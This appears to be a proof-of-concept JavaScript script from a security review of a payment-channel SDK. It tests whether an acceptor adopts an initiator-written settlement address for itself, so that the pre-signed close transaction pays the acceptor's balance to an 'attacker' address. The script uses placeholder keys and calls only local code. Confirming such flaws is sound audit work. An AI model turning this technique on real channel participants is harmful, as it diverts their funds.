// Read-only PoC: does the acceptor adopt the initiator-supplied settlementAddress
// for its OWN party, and does the pre-signed settlement pay the acceptor's
// balance to that address?
const path = '/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia/dist/cjs';
const { acceptChannel } = require(path + '/channel.js');
const { resolveChannelProgram } = require(path + '/program.js');
const { buildUnsignedClosePackage } = require(path + '/close-package.js');
const { computeScriptAddress } = require('@totemsdk/core');

(async () => {
  const alice = '0x' + 'a'.repeat(64);
  const bob   = '0x' + 'b'.repeat(64);
  const attackerPayout = '0x' + 'c'.repeat(64);

  const localParty  = { partyId: 'alice', publicKeyDigest: alice, addressIndex: 0, settlementAddress: '0x' + 'd'.repeat(64), transportPubkey: '0x' + '1'.repeat(64) };
  // Bob's record is written by Alice. Bob's "agreed" address is set to Alice's.
  const remoteParty = { partyId: 'bob', publicKeyDigest: bob, addressIndex: 0, settlementAddress: attackerPayout, transportPubkey: '0x' + '2'.repeat(64) };

  const program = resolveChannelProgram({ id: 'eltoo-payment', version: 1 });
  const channelId = 'chan-poc-1';
  const fundingScript = program.buildScript([localParty, remoteParty], { contestDelayBlocks: 256, domainId: channelId });

  const proposal = {
    channelId,
    localParty,
    remoteParty,
    localAmount: 100000000000000000000000000000000000000000000n,
    remoteAmount: 200000000000000000000000000000000000000000000n,
    tokenId: '0x00',
    tokenScale: 0,
    fundingScript,
    programId: 'eltoo-payment',
    programVersion: 1,
    fundingAddress: computeScriptAddress(fundingScript),
    fundingTxId: 'tx',
    fundingCoinId: '0x' + 'e'.repeat(64),
    contestDelayBlocks: 256,
  };

  const channel = await acceptChannel(proposal, undefined, 0, {
    localPublicKeyDigest: bob,                 // Bob is the acceptor
    remoteTransportPubkey: '0x' + '1'.repeat(64),
  });

  console.log('acceptor parties:', JSON.stringify(channel.parties.map(p => ({ id: p.partyId, settlementAddress: p.settlementAddress }))));

  // What the pre-signed close package would pay at the initial state.
  const { buildStateUpdate } = require(path + '/sign.js');
  const unsigned = buildStateUpdate(channel, { newSequence: 0, newBalances: { ...channel.balances } }, { publicKeyDigest: bob });
  const pkg = unsigned.unsignedClosePackage;
  const decoded = require('@totemsdk/tx-builder').deserializeDraft(pkg.settlement.txHex);
  console.log('settlement outputs:', JSON.stringify(decoded.outputs.map(o => ({ address: o.address, amount: o.amount.toString() }))));
  console.log('bob payout address === attacker:', decoded.outputs.some(o => o.address === attackerPayout));
})().catch(e => { console.error('ERR', e); process.exit(1); });
